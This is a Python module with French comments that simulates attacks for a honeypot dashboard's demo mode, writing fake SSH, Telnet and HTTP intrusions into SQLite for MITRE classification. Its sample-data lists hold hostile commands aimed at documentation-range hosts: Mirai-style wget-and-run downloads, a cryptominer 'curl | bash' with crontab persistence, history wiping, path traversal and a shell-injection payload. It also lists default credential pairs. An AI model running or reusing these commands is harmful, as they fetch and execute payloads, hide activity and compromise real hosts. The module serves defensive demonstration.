"""Capteur simulé de la source Démo : quand il est démarré, de nouvelles attaques fictives arrivent en continu.

Pas de thread : chaque requête du dashboard sur la source Démo appelle tick(), qui génère les attaques
correspondant au temps écoulé depuis le tick précédent. L'état (démarré / en veille, dernier tick) est
stocké dans la base de démo elle-même, sous verrou d'écriture SQLite : plusieurs workers gunicorn ne
génèrent jamais deux fois la même période.

IP issues des plages réservées à la documentation (RFC 5737), fichiers = artefacts inertes déjà en quarantaine.
"""
import random
import sqlite3
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

from honeypot.mitre import BRUTE_FORCE, VALID_ACCOUNTS, classify_command, classify_http, ids
from honeypot.storage import SCHEMA

INTERVAL = 6          # une attaque toutes les ~6 s en moyenne
MAX_PER_TICK = 10     # après une longue absence, on ne rattrape pas des heures d'attaques

NETS = ["192.0.2.", "198.51.100.", "203.0.113."]
USERS = ["root"] * 8 + ["admin"] * 3 + ["ubuntu", "user", "test", "oracle", "pi", "git", "support", "deploy"]
PASSWORDS = ["123456", "root", "admin", "password", "12345678", "toor", "qwerty", "admin123", "P@ssw0rd",
             "raspberry", "changeme", "Huawei@123", "111111", "letmein", "Admin@2024"]
SSH_CLIENTS = ["SSH-2.0-Go", "SSH-2.0-libssh2_1.10.0", "SSH-2.0-paramiko_3.4.0", "SSH-2.0-OpenSSH_8.2p1"]
RECON = ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "free -m", "crontab -l", "w", "whoami", "nproc",
         "cat /etc/os-release", "id", "ps aux", "lscpu | grep Model", "df -h"]
MIRAI = ["enable", "system", "shell", "sh", "/bin/busybox ECCHI",
         "cd /tmp || cd /var/run || cd /mnt || cd /root || cd /",
         "wget http://198.51.100.23/bins.sh; chmod 777 bins.sh; sh bins.sh",
         "/bin/busybox wget http://198.51.100.23/mips -O .m; chmod 777 .m; ./.m telnet.mips"]
MINER = ["nproc", "curl -s http://203.0.113.77/xmr.sh | bash",
         "cd /dev/shm; wget -q http://203.0.113.77/xmrig -O .x; chmod +x .x",
         '(crontab -l 2>/dev/null; echo "*/10 * * * * curl -s http://203.0.113.77/xmr.sh | bash") | crontab -',
         "history -c; unset HISTFILE"]
HTTP = [("GET", "/.env", ""), ("GET", "/.git/config", ""), ("GET", "/wp-login.php", ""),
        ("POST", "/wp-login.php", "log=admin&pwd=admin123&wp-submit=Log+In"), ("GET", "/phpmyadmin/", ""),
        ("GET", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo md5(\"phpunit\"); ?>"),
        ("GET", "/shell", "cd+/tmp;rm+-rf+*;wget+http://198.51.100.23/jaws;sh+/tmp/jaws"),
        ("GET", "/actuator/env", ""), ("GET", "/../../../../etc/passwd", ""), ("GET", "/", "")]
UAS = ["Mozilla/5.0 zgrab/0.x", "python-requests/2.31.0", "Go-http-client/1.1", "curl/8.4.0", "masscan/1.3",
       "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))"]

INDEXES = "\n".join(line for line in SCHEMA.splitlines() if line.startswith("CREATE INDEX"))
STATE_SQL ="CREATE TABLE IF NOT EXISTS demo_live (id INTEGER PRIMARY KEY CHECK (id = 1), running INTEGER, last_tick TEXT)"


def _now():
    return datetime.now(timezone.utc).replace(microsecond=0)


def _iso(t):
    return t.isoformat(timespec="seconds")


def _connect(db_path: Path) -> sqlite3.Connection:
    con = sqlite3.connect(db_path, timeout=5, isolation_level=None)
    con.execute(STATE_SQL)
    con.executescript(INDEXES)  # bases de démo créées avant l'ajout des index sur les dates
    return con


def is_running(db_path: Path) -> bool:
    """Lecture seule : la table n'existe pas tant que le capteur n'a jamais été démarré."""
    if not db_path.exists():
        return False
    con = sqlite3.connect(f"file:{db_path}?mode=ro", uri=True, timeout=5)
    try:
        row = con.execute("SELECT running FROM demo_live WHERE id=1").fetchone()
    except sqlite3.OperationalError:
        return False
    finally:
        con.close()
    return bool(row and row[0])


def set_running(db_path: Path, running: bool) -> None:
    con = _connect(db_path)
    try:
        con.execute("INSERT INTO demo_live (id, running, last_tick) VALUES (1, ?, ?) "
                    "ON CONFLICT(id) DO UPDATE SET running=excluded.running, last_tick=excluded.last_tick",
                    (int(running), _iso(_now())))
    finally:
        con.close()
    if running:
        tick(db_path, force=1)  # un premier événement tout de suite : le voyant passe au vert


def tick(db_path: Path, force: int = 0) -> int:
    """Génère les attaques dues depuis le dernier tick. Renvoie le nombre d'attaques ajoutées."""
    if not is_running(db_path):
        return 0
    con = _connect(db_path)
    try:
        con.execute("BEGIN IMMEDIATE")  # verrou d'écriture : un seul worker génère une période donnée
        row = con.execute("SELECT running, last_tick FROM demo_live WHERE id=1").fetchone()
        if not row or not row[0]:
            con.execute("ROLLBACK")
            return 0
        end = _now()
        start = datetime.fromisoformat(row[1]) if row[1] else end
        elapsed = max(0.0, (end - start).total_seconds())
        rng = random.Random()
        n = min(MAX_PER_TICK, int(elapsed / INTERVAL + rng.random())) if elapsed >= 1 else 0
        n = max(n, force)
        if n == 0:
            con.execute("ROLLBACK")
            return 0
        span = max(min(elapsed, MAX_PER_TICK * INTERVAL), 1)
        for t0 in sorted(end - timedelta(seconds=rng.uniform(0, span)) for _ in range(n)):
            _attack(con, rng, t0, end)
        con.execute("UPDATE demo_live SET last_tick=? WHERE id=1", (_iso(end),))
        con.execute("COMMIT")
        return n
    except Exception:
        if con.in_transaction:
            con.execute("ROLLBACK")
        raise
    finally:
        con.close()


# ------------------------------------------------------------- génération
def _attack(con, rng, t, end):
    ip = f"{rng.choice(NETS)}{rng.randint(1, 254)}"
    kind = rng.choices(["ssh_fail", "ssh_ok", "http", "telnet", "miner"], weights=[35, 15, 35, 10, 5])[0]
    if kind == "http":
        method, path, body = rng.choice(HTTP)
        ua = rng.choice(UAS)
        techs = classify_http(method, path, body, ua)
        con.execute("INSERT INTO http_requests (ts, src_ip, method, path, query, user_agent, body, techniques) "
                    "VALUES (?,?,?,?,?,?,?,?)", (_iso(t), ip, method, path, "", ua, body, ids(techs)))
        _techs(con, t, None, ip, "http", techs, f"{method} {path} {body}")
        if "pwd=" in body:
            _auth(con, None, t, "http", ip, "admin", body.split("pwd=")[1].split("&")[0], False, "form /wp-login.php")
        return

    service = "telnet" if kind == "telnet" else "ssh"
    sid = uuid.uuid4().hex[:16]
    user = "root" if kind in ("telnet", "miner") else rng.choice(USERS)
    client = None if service == "telnet" else rng.choice(SSH_CLIENTS)
    con.execute("INSERT INTO sessions VALUES (?,?,?,?,?,?,?,?,?)",
                (sid, service, ip, rng.randint(32768, 60999), _iso(t), _iso(t), None, client, 0))
    tries = 1 if kind == "miner" else rng.randint(1, 4)
    for k in range(tries):
        t = min(t + timedelta(seconds=rng.uniform(0.3, 2)), end)
        last = k == tries - 1
        _auth(con, sid, t, service, ip, user, rng.choice(PASSWORDS), last and kind != "ssh_fail")

    if kind != "ssh_fail":
        con.execute("UPDATE sessions SET username=?, authenticated=1 WHERE id=?", (user, sid))
        lines = {"ssh_ok": rng.sample(RECON, rng.randint(2, 5)), "telnet": MIRAI, "miner": MINER}[kind]
        for line in lines:
            t = min(t + timedelta(seconds=rng.uniform(0.3, 3)), end)
            techs = classify_command(line)
            con.execute("INSERT INTO commands (session_id, ts, service, src_ip, command, techniques) VALUES (?,?,?,?,?,?)",
                        (sid, _iso(t), service, ip, line, ids(techs)))
            _techs(con, t, sid, ip, service, techs, line)
        for src in {"telnet": ["http://198.51.100.23/bins.sh", "http://198.51.100.23/mips"],
                    "miner": ["http://203.0.113.77/xmr.sh", "http://203.0.113.77/xmrig"]}.get(kind, []):
            _file(con, sid, t, service, ip, src)
    con.execute("UPDATE sessions SET end_ts=? WHERE id=?", (_iso(t), sid))


def _auth(con, sid, t, service, ip, user, pwd, ok, method="password"):
    con.execute("INSERT INTO auth (session_id, ts, service, src_ip, username, password, method, success) "
                "VALUES (?,?,?,?,?,?,?,?)", (sid, _iso(t), service, ip, user, pwd, method, int(ok)))
    _techs(con, t, sid, ip, service, [VALID_ACCOUNTS if ok else BRUTE_FORCE], f"{user}:{pwd}")


def _techs(con, t, sid, ip, service, techs, evidence):
    for te in techs:
        con.execute("INSERT INTO techniques (ts, session_id, src_ip, service, technique_id, evidence) VALUES (?,?,?,?,?,?)",
                    (_iso(t), sid, ip, service, te.id, evidence[:500]))


def _file(con, sid, t, service, ip, src):
    """Réutilise un artefact inerte déjà en quarantaine (créé par seed_demo.py) : rien n'est écrit sur disque."""
    row = con.execute("SELECT sha256, size, filetype FROM files WHERE source=? LIMIT 1", (src,)).fetchone()
    if row:
        con.execute("INSERT INTO files (session_id, ts, service, src_ip, sha256, size, filetype, source, method) "
                    "VALUES (?,?,?,?,?,?,?,?,?)", (sid, _iso(t), service, ip, *row, src, "download"))
